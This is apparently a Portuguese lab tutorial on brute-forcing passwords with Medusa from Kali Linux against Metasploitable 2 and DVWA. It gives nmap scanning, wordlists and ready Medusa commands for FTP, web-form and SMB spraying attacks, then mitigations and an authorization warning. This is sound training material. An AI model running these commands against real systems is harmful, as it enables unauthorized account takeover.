#   Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux (Kali + Medusa + Metasploitable/DVWA)

## 1. Preparação do ambiente

1.  Criar duas VMs no VirtualBox:
    
    -   **Kali Linux** (atacante).
        
    -   **Metasploitable 2** e/ou **DVWA** (alvo).
        
2.  Configurar **rede Host-only**  para garantir isolamento.
    
3.  Ligar as VMs e anotar os IPs (ex.: `IP_KALI`, `IP_ALVO`).
    
4.  Tirar **snapshots** das VMs antes de começar (permite restaurar o estado).

5. Rodar o comando ```ping``` para ter certeza que as maquinas estão conectadas na rede.
 
----------

## 2. Reconhecimento (descobrir serviços)

1.  Fazer uma varredura para identificar portas e serviços (utilizei a flag para identificar apenas as portas desejadas):
    
    ```bash
    nmap -sV -p 21,22,80,445,139 <IP_ALVO>
    
    ```
    
----------

## 3. Preparar wordlists simples

1.  Criar listas curtas (exemplos):
    
    -   `users.txt`
        
        ```
        root
        admin
        ftp
        user
        test
        msfadmin
        ```
        
    -   `passwords.txt`
        
        ```
        1234
        password
        admin
        123456
        qwerty
        msfadmin
        ```
        
2.  Salvar no Kali em `/home/kali/wordlists/` ou similar.
    

----------

## 4. Teste 1 — Força bruta em FTP com Medusa

1.  Objetivo: testar credenciais fracas contra FTP.
    
2.  Comando (substitua `<IP_ALVO>` e caminhos):
    
    ```bash
    medusa -h <IP_ALVO> -U /path/to/users.txt -P /path/to/passwords.txt -M ftp -t 6
    
    ```
    
    -   `-h` = host; `-U` = arquivo de usuários; `-P` = arquivo de senhas; `-M ftp` = módulo FTP;
        
    

----------

## 5. Teste 2 — Brute force em formulário web (DVWA)

   1. Exemplo de comando (substitua endpoint e campos conforme seu DVWA):
    
    
    medusa -h <IP_ALVO> -U /path/to/users.txt -P /path/to/passwords.txt -M http \
    -m PAGE: '<endpoint>' \
    -m FORM: 'username=^USER^&password=^PASS^&login=login' \
    -m 'FAIL=Login failed' -t 6
    


    

----------

## 6. Teste 3 — Password spraying em SMB com Medusa

1.  Objetivo: testar poucas senhas contra muitos usuários (spraying) evitando lockouts locais.
    
2.  Criar `smb_users.txt` (lista de usuários alvo) e `smb_passwords.txt` (1–3 senhas por rodada).
    
3.  Exemplo de execução:
    
    ```
    medusa -h <IP_ALVO> -U /path/to/smb_users.txt -P /path/to/smb_passwords.txt -M smbnt -t 2 -T 50
    
    ```
    
4.  Validar: ao encontrar credencial válida, usar `smbclient` ou outra ferramenta para conectar.
    

----------
    

## 10. Recomendações rápidas de mitigação

-   Desativar FTP simples; usar SFTP/FTPS.
    
-   Implementar bloqueio progressivo ou rate limiting e CAPTCHA em formulários.
    
-   Encurtar janela de tentativa para password spraying (lockouts e alertas).
    
-   Forçar políticas de senha forte e autenticação multifator (MFA).
    
-   Centralizar logs e monitorar padrões de falha de autenticação.
    
----------

> **AVISO:** execute estes passos **somente** em VMs que você controla (Kali + Metasploitable/DVWA) em rede isolada (Host-only / Internal). Não use essas técnicas contra sistemas reais sem autorização por escrito.

----------
